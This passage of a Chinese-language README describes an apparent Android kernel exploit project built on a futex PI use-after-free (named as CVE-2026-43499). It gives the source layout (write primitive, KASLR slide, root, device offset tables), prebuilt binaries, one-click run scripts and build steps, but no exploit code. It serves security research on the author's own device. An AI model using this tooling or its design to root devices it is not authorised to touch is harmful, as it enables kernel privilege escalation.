├── build.sh             构建 glk_scan（NDK 路径走 NDK_CC/NDK_ROOT 环境变量）
├── run_limited.py       跑 Python 的 5G 内存硬上限包装（Windows Job Object）
├── src/                 利用源码
│   ├── core/            主逻辑（futex 幽灵、写原语、slide、root）
│   └── devices/         各机型偏移表（pd2353/ 是本机；另有 13 个其他机型条目，
│                        来自上游通用偏移库，未在本机验证）
├── tools/               宿主机脚本与设备侧探针源码
│   ├── run_w1w2.py      **一键脚本**：等启动 → 测 slide → W1+W2 → 抓日志
│   ├── ksu_lateload.py  KernelSU late-load 一键脚本（下载/校验/加载/验证 + 网络修复）
│   ├── perf_ip.c        采内核 IP/SP/调用链（模式 0 nanosleep / 1 futex / 2 setsockopt / 5 ptrace）
│   ├── perf_leak.c      验证 perf tracepoint 泄漏 task_struct
│   ├── perf_tid.c       按 TID 采全寄存器（受 IP 偏置限制，实测难用）
│   ├── ptrace_probe.c   验证 PTRACE_SETREGSET(NT_PRFPREG, len=0x210) 返回 0
│   ├── slide_from_perf.py  纯 IP 拟合（备用，优先用锚点法）
│   ├── analyze_ptrace_sp.py / dump_cluster_chains.py  SP 簇/调用链映射到符号
│   ├── glk32_pre.c      32 位 compat MCAST 载体预检（历史）
│   ├── run_phase.py     早期单相位脚本（已被 run_w1w2.py 取代）
│   └── measure_a.sh     早期「起幽灵+perf 采样」设备脚本（历史）
├── prebuilt/            已编译好的设备二进制（aarch64 ELF）
│   └── glk_scan / perf_ip / perf_leak / perf_tid / ptrace_probe
└── evidence/            设备 profile（偏移）、panic 记录样本、运行日志
```

**Python 依赖**：`tools/analyze_ptrace_sp.py` 需要 `pyelftools`（`pip install
pyelftools`）；其余脚本只用标准库。`tools/ksu_lateload.py` 的下载临时目录默认是
仓库**上一级**的 `tmp/ksu`，可用环境变量 `KSU_TMP_DIR` 覆盖到别处。

### 构建

```bash
# Git Bash（Windows）示例；NDK 路径按本机给
export NDK_ROOT=/path/to/android-ndk-r27c
API=34 ./build.sh            # 生成 prebuilt/glk_scan
```

或直接用 `prebuilt/` 里已编好的（与本机同内核构建才能用）。

---

## 附：相关漏洞与致谢

- **CVE-2026-43499（GhostLock）** — futex PI 链 UAF。
- `kernelsnitch/` 整套实现源自 **lukasmaar/kernelsnitch**（MIT License，
  NDSS'25 / BlackHat Asia'25），本项目做了 5.10 / ARM64 适配。
- 其中 `futex_hash.h` 的 hash 函数参考了 Bob Jenkins（lookup3）与
  Jozsef Kadlecsik 的公开代码（见文件头版权声明）。
- vivo OTA 协议解析思路参考 `JerryTse-OSS/VIVO-OTA-Tracker`。
- `src/devices/` 下非 pd2353 的机型偏移表来自上游通用偏移库，未在本机验证。

> 再次提醒：**本项目由 AI 生成，仅用于作者个人设备的安全研究**。使用风险自负。
